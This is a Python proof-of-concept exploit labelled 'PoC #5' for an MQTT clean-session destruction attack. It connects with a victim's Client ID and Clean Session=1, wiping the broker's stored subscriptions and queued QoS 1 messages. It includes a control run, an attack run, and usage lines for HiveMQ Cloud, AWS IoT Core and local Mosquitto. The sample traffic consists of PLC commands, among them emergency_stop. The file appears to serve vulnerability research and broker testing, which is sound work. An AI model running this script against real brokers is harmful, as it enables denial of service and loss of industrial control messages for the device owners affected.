#!/usr/bin/env python3
"""
PoC #5 — Clean Session State Destruction Attack

Vulnerability:
  An attacker who knows (or guesses) a victim's MQTT Client ID can destroy
  the victim's persistent session by connecting with the same Client ID
  and Clean Session=1. This causes the broker to discard:
    - All stored subscriptions
    - All queued QoS 1/2 messages waiting for delivery
  The victim loses data and must re-subscribe from scratch.

Attack flow:
  1. Victim connects with Client ID "plc-main-01", Clean Session=0, subscribes
  2. Victim goes offline (network interruption)
  3. QoS 1 messages published while victim is offline (broker queues them)
  4. Attacker connects with Client ID "plc-main-01", Clean Session=1
     → Broker destroys the persistent session
  5. Attacker disconnects
  6. Victim reconnects → Session Present=0, subscriptions gone, messages lost

Usage:
  # HiveMQ Cloud
  python poc.py --host <endpoint>.s1.eu.hivemq.cloud --port 8883 \\
    --tls --username <user> --password <pass>

  # AWS IoT Core (mTLS)
  python poc.py --host <endpoint>.iot.<region>.amazonaws.com --port 8883 \\
    --tls --ca-cert AmazonRootCA1.pem \\
    --client-cert device-01.cert.pem --client-key device-01.private.key

  # Local Mosquitto
  python poc.py --host localhost --port 1883

Requirements:
  pip install paho-mqtt
"""

import argparse
import json
import ssl
import sys
import threading
import time
from datetime import datetime, timezone

try:
    import paho.mqtt.client as mqtt
    from paho.mqtt.enums import CallbackAPIVersion
    CBV1 = CallbackAPIVersion.VERSION1
except ImportError:
    print("[ERROR] paho-mqtt not installed. Run: pip install paho-mqtt")
    sys.exit(1)

SEP = "=" * 70
THIN = "-" * 70

VICTIM_CLIENT_ID = "plc-main-01"
TOPIC = "factory/plc/cmd"
QOS = 1


def ts():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def log(msg):
    print(f"  [{ts()}] {msg}")


def banner(title):
    print(f"\n{SEP}\n  {title}\n{SEP}")


def make_client(args, client_id, clean_session=True):
    c = mqtt.Client(CBV1, client_id=client_id,
                    protocol=mqtt.MQTTv311, clean_session=clean_session)
    if args.tls:
        if args.ca_cert or args.client_cert:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            if args.ca_cert:
                ctx.load_verify_locations(args.ca_cert)
            else:
                ctx.load_default_certs()
            if args.client_cert and args.client_key:
                ctx.load_cert_chain(args.client_cert, args.client_key)
            c.tls_set_context(ctx)
        else:
            c.tls_set()
    if args.username:
        c.username_pw_set(args.username, args.password)
    return c


def run_control_group(args):
    """Control: no attacker, verify offline QoS 1 queue works normally."""
    banner("CONTROL GROUP — No attacker (verify offline queue works)")

    # Step 1: Victim establishes persistent session
    log("STEP 1: Victim connects (Clean Session=0), subscribes")
    # First clean any old session
    cleaner = make_client(args, VICTIM_CLIENT_ID, clean_session=True)
    cleaner.connect(args.host, args.port)
    cleaner.loop_start()
    time.sleep(0.5)
    cleaner.disconnect()
    cleaner.loop_stop()
    time.sleep(0.5)

    device = make_client(args, VICTIM_CLIENT_ID, clean_session=False)
    sub_done = threading.Event()
    device.on_subscribe = lambda c, u, mid, qos: sub_done.set()
    device.connect(args.host, args.port)
    device.loop_start()
    device.subscribe(TOPIC, qos=QOS)
    sub_done.wait(timeout=5)
    log(f"Subscribed to '{TOPIC}' (QoS {QOS})")

    # Step 2: Victim disconnects
    log("STEP 2: Victim disconnects (session retained by broker)")
    device.disconnect()
    device.loop_stop()
    time.sleep(1)

    # Step 3: Publish messages while victim is offline
    test_messages = [
        {"seq": 1, "cmd": "read_register", "addr": 40001},
        {"seq": 2, "cmd": "write_coil", "addr": 100, "value": True},
        {"seq": 3, "cmd": "emergency_stop"},
    ]
    log(f"STEP 3: Publishing {len(test_messages)} QoS 1 messages while victim is offline")
    publisher = make_client(args, "msg-publisher-ctrl", clean_session=True)
    publisher.connect(args.host, args.port)
    publisher.loop_start()
    time.sleep(0.5)
    for msg in test_messages:
        publisher.publish(TOPIC, json.dumps(msg), qos=QOS)
        time.sleep(0.2)
    publisher.disconnect()
    publisher.loop_stop()
    time.sleep(1)

    # Step 4: Victim reconnects
    log("STEP 4: Victim reconnects (Clean Session=0), checking queued messages")
    received = []
    all_received = threading.Event()
    connack_flags = {}

    def on_connect(c, u, flags, rc):
        sp = flags.get("session present", 0) if isinstance(flags, dict) else flags
        connack_flags["session_present"] = sp
        connack_flags["rc"] = rc

    def on_message(c, u, msg):
        received.append(msg.payload.decode())
        if len(received) >= len(test_messages):
            all_received.set()

    device2 = make_client(args, VICTIM_CLIENT_ID, clean_session=False)
    device2.on_connect = on_connect
    device2.on_message = on_message
    device2.connect(args.host, args.port)
    device2.loop_start()
    all_received.wait(timeout=8)
    device2.disconnect()
    device2.loop_stop()

    sp = connack_flags.get("session_present", "?")
    log(f"CONNACK Session Present = {sp}")
    log(f"Queued messages received: {len(received)}/{len(test_messages)}")

    if len(received) == len(test_messages):
        log("[PASS] Control group: all queued messages delivered")
        return True
    else:
        log(f"[FAIL] Control group: expected {len(test_messages)}, got {len(received)}")
        log("  (Broker may not support persistent sessions or QoS 1 queueing)")
        return False


def run_attack_group(args):
    """Attack: attacker uses same Client ID + Clean Session=1 to destroy session."""
    banner("ATTACK GROUP — Clean Session Destruction")

    # Step 1: Victim establishes persistent session
    log("STEP 1: Victim connects (Clean Session=0), subscribes")
    cleaner = make_client(args, VICTIM_CLIENT_ID, clean_session=True)
    cleaner.connect(args.host, args.port)
    cleaner.loop_start()
    time.sleep(0.5)
    cleaner.disconnect()
    cleaner.loop_stop()
    time.sleep(0.5)

    device = make_client(args, VICTIM_CLIENT_ID, clean_session=False)
    sub_done = threading.Event()
    device.on_subscribe = lambda c, u, mid, qos: sub_done.set()
    device.connect(args.host, args.port)
    device.loop_start()
    device.subscribe(TOPIC, qos=QOS)
    sub_done.wait(timeout=5)
    log(f"Subscribed to '{TOPIC}' (QoS {QOS})")

    # Step 2: Victim disconnects
    log("STEP 2: Victim disconnects (session retained by broker)")
    device.disconnect()
    device.loop_stop()
    time.sleep(1)

    # Step 3: Publish messages
    test_messages = [
        {"seq": 1, "cmd": "read_register", "addr": 40001},
        {"seq": 2, "cmd": "write_coil", "addr": 100, "value": True},
        {"seq": 3, "cmd": "emergency_stop"},
    ]
    log(f"STEP 3: Publishing {len(test_messages)} QoS 1 messages while victim is offline")
    publisher = make_client(args, "msg-publisher-atk", clean_session=True)
    publisher.connect(args.host, args.port)
    publisher.loop_start()
    time.sleep(0.5)
    for msg in test_messages:
        publisher.publish(TOPIC, json.dumps(msg), qos=QOS)
        time.sleep(0.2)
    publisher.disconnect()
    publisher.loop_stop()
    time.sleep(1)

    # Step 4: ATTACKER connects with same Client ID + Clean Session=1
    log("STEP 4: >>> ATTACKER connects: Client ID='plc-main-01', Clean Session=1 <<<")
    attacker_flags = {}

    def on_atk_connect(c, u, flags, rc):
        sp = flags.get("session present", 0) if isinstance(flags, dict) else flags
        attacker_flags["session_present"] = sp
        attacker_flags["rc"] = rc

    attacker = make_client(args, VICTIM_CLIENT_ID, clean_session=True)
    attacker.on_connect = on_atk_connect
    attacker.connect(args.host, args.port)
    attacker.loop_start()
    time.sleep(1.5)
    log(f"Attacker CONNACK: rc={attacker_flags.get('rc','?')}, "
        f"Session Present={attacker_flags.get('session_present','?')}")
    log(">>> Broker has destroyed the persistent session for 'plc-main-01' <<<")
    attacker.disconnect()
    attacker.loop_stop()
    time.sleep(1)

    # Step 5: Victim reconnects
    log("STEP 5: Victim reconnects (Clean Session=0), checking session state")
    received = []
    all_received = threading.Event()
    connack_flags = {}

    def on_connect(c, u, flags, rc):
        sp = flags.get("session present", 0) if isinstance(flags, dict) else flags
        connack_flags["session_present"] = sp

    def on_message(c, u, msg):
        received.append(msg.payload.decode())
        if len(received) >= len(test_messages):
            all_received.set()

    device2 = make_client(args, VICTIM_CLIENT_ID, clean_session=False)
    device2.on_connect = on_connect
    device2.on_message = on_message
    device2.connect(args.host, args.port)
    device2.loop_start()
    all_received.wait(timeout=8)
    device2.disconnect()
    device2.loop_stop()

    sp = connack_flags.get("session_present", "?")
    log(f"CONNACK Session Present = {sp}")
    log(f"Queued messages received: {len(received)}/{len(test_messages)}")

    attack_success = (len(received) == 0)

    print(f"\n{THIN}")
    if attack_success:
        log("[VULNERABILITY CONFIRMED]")
        log("")
        log("The attacker connected with the victim's Client ID and Clean Session=1.")
        log("The broker destroyed the victim's persistent session, causing:")
        log("  - All stored subscriptions: LOST")
        log(f"  - All {len(test_messages)} queued QoS 1 messages: LOST")
        log("  - Session Present on victim reconnect: 0 (no session)")
        log("")
        log("The attacker sent only 1 CONNECT packet. No PUBLISH, no SUBSCRIBE.")
    else:
        log("[NOT VULNERABLE]")
        log(f"Victim still received {len(received)} queued messages after attack.")
        log("The broker may bind Client ID to authenticated identity.")

    return attack_success


def main():
    parser = argparse.ArgumentParser(
        description="PoC #5 — Clean Session State Destruction Attack")
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, default=1883)
    parser.add_argument("--tls", action="store_true")
    parser.add_argument("--username", default=None)
    parser.add_argument("--password", default=None)
    parser.add_argument("--ca-cert", default=None)
    parser.add_argument("--client-cert", default=None)
    parser.add_argument("--client-key", default=None)
    parser.add_argument("--phase", choices=["control", "attack", "both"],
                        default="both")
    args = parser.parse_args()

    results = {}

    if args.phase in ("control", "both"):
        results["control"] = run_control_group(args)

    if args.phase in ("attack", "both"):
        results["attack"] = run_attack_group(args)

    banner("SUMMARY")
    for name, ok in results.items():
        status = "[PASS]" if ok else "[FAIL]"
        log(f"{name}: {status}")

    if "control" in results and "attack" in results:
        if results["control"] and results["attack"]:
            log("")
            log("CONCLUSION: Persistent session can be destroyed by any client")
            log("that connects with the same Client ID + Clean Session=1.")
            log("This is a targeted DoS + data loss attack.")
        elif results["control"] and not results["attack"]:
            log("")
            log("CONCLUSION: Broker appears to protect sessions (not vulnerable).")
        elif not results["control"]:
            log("")
            log("CONCLUSION: Broker does not support persistent sessions / QoS 1 queueing.")
            log("Cannot determine vulnerability status.")

    return 0 if all(results.values()) else 1


if __name__ == "__main__":
    sys.exit(main())
